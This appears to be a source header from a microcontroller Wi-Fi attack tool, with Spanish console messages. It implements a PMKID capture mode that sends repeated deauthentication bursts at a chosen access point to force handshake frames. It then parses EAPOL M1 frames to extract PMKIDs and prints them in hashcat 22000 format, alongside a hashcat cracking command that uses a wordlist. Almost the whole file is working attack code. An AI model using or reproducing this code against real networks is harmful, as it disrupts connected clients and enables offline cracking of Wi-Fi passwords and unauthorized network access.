#pragma once
#include "core.h"

#define PM_PULSE_MS  1500
#define PM_LISTEN_MS 6000
#define PM_CYCLES    4

pmkid_rec_t pmkidList[MAX_PMKID];
volatile bool pmNew=false, pmTargetM1=false;
int pmState=0; unsigned long pmPhase=0, pmLastDeauth=0; int pmCycle=0;

bool pm_extractPMKID(const uint8_t*p,uint16_t len,uint8_t hdrLen,uint8_t*out){
  uint16_t e=hdrLen+8;
  if(len < e+99+22) return false;
  uint16_t kdl=(p[e+97]<<8)|p[e+98];
  if(kdl<22) return false;
  uint16_t kd=e+99;
  if(p[kd]==0xdd&&p[kd+1]==0x14&&p[kd+2]==0x00&&p[kd+3]==0x0f&&p[kd+4]==0xac&&p[kd+5]==0x04){
    memcpy(out,&p[kd+6],16); return true;
  }
  return false;
}
void pm_addPmkid(const uint8_t*pm,const uint8_t*ap,const uint8_t*sta,const char*essid){
  for(int i=0;i<MAX_PMKID;i++) if(pmkidList[i].used&&sameMac(pmkidList[i].apMac,ap)) return;
  for(int i=0;i<MAX_PMKID;i++) if(!pmkidList[i].used){
    memcpy(pmkidList[i].pmkid,pm,16); memcpy(pmkidList[i].apMac,ap,6); memcpy(pmkidList[i].staMac,sta,6);
    strncpy(pmkidList[i].essid,essid,32); pmkidList[i].essid[32]=0; pmkidList[i].used=true; pmNew=true; return;
  }
}

void pmkid_sniff(const uint8_t*p,uint16_t len,const wifi_mac_hdr_t*hdr,uint8_t fsub){
  uint8_t hdrLen=(fsub==8)?26:24;
  if(len<hdrLen+12) return;
  if(p[hdrLen+6]!=0x88||p[hdrLen+7]!=0x8E) return;
  uint16_t e=hdrLen+8;
  if(p[e]!=0x02||p[e+1]!=0x03) return;
  uint16_t ki=(p[e+5]<<8)|p[e+6];
  bool ack=ki&0x0080, mic=ki&0x0100;
  if(!(ack&&!mic)) return;                 // solo M1 (AP -> cliente)
  const uint8_t*apMac=hdr->addr2; const uint8_t*staMac=hdr->addr1;
  ap_t*a=apByBssid(apMac); if(a) a->m1Seen=true;
  if(targetSet && sameMac(apMac,targetBssidPtr())) pmTargetM1=true;
  uint8_t pm[16];
  if(pm_extractPMKID(p,len,hdrLen,pm)){ if(a) a->pmkidPresent=true; pm_addPmkid(pm,apMac,staMac,ssidByBssid(apMac)); }
}

void pm_dump(){
  if(!pmkidList[0].used){ Serial.println(">> no se capturo ningun PMKID."); return; }
  Serial.println("\n===== PMKID DUMP (hashcat 22000) =====");
  Serial.println("# hashcat -m 22000 pmkid.22000 rockyou.txt");
  for(int i=0;i<MAX_PMKID;i++){ if(!pmkidList[i].used)continue;
    Serial.print("WPA*01*");
    for(int j=0;j<16;j++) Serial.printf("%02x",pmkidList[i].pmkid[j]); Serial.print("*");
    for(int j=0;j<6;j++)  Serial.printf("%02x",pmkidList[i].apMac[j]); Serial.print("*");
    for(int j=0;j<6;j++)  Serial.printf("%02x",pmkidList[i].staMac[j]); Serial.print("*");
    for(int j=0;pmkidList[i].essid[j];j++) Serial.printf("%02x",(uint8_t)pmkidList[i].essid[j]);
    Serial.println("***");
  }
  Serial.println("===== END =====\n");
}

bool pmkid_handleCommand(String cmd){
  if(cmd.equalsIgnoreCase("pmkiddump")){ pm_dump(); return true; }
  if(!cmd.equalsIgnoreCase("pmkid")) return false;
  if(!targetSet){Serial.println(">> fija un objetivo primero.");return true;}
  if(g_activeMode!=""){Serial.printf(">> ya hay un modo activo: %s.\n",g_activeMode.c_str());return true;}
  g_activeMode="pmkid"; pmState=1; pmPhase=millis(); pmCycle=1; pmTargetM1=false; g_deauthSent=0;
  Serial.println(">> PMKID: forzando el M1 del objetivo...");
  return true;
}
void pmkid_loop(){
  if(pmNew){ pmNew=false; Serial.println(">> PMKID CAPTURADO! escribi 'pmkiddump'."); }
  if(g_activeMode!="pmkid") return;
  unsigned long now=millis();
  if(g_stopRequest){ pmState=0; g_activeMode=""; g_stopRequest=false; Serial.println(">> pmkid detenido."); return; }
  if(pmState==1){
    if(now-pmPhase<PM_PULSE_MS){ if(now-pmLastDeauth>=DEAUTH_INTERVAL){pmLastDeauth=now;deauthBurst();} }
    else { pmState=2; pmPhase=now; Serial.println(">> escuchando el M1..."); }
  } else if(pmState==2){
    if(pmTargetM1){ ap_t*a=apByBssid(targetBssidPtr()); pmState=0; g_activeMode="";
      if(a&&a->pmkidPresent) Serial.println(">> M1 con PMKID. escribi 'pmkiddump'.");
      else Serial.println(">> M1 capturado SIN PMKID -> este AP no es vulnerable a PMKID. (hallazgo)"); }
    else if(now-pmPhase>PM_LISTEN_MS){
      if(pmCycle<PM_CYCLES){pmCycle++;pmState=1;pmPhase=now;Serial.printf(">> reintento %d/%d...\n",pmCycle,PM_CYCLES);}
      else { pmState=0; g_activeMode=""; Serial.println(">> no llego el M1. genera trafico en el cliente y reintenta."); }
    }
  }
}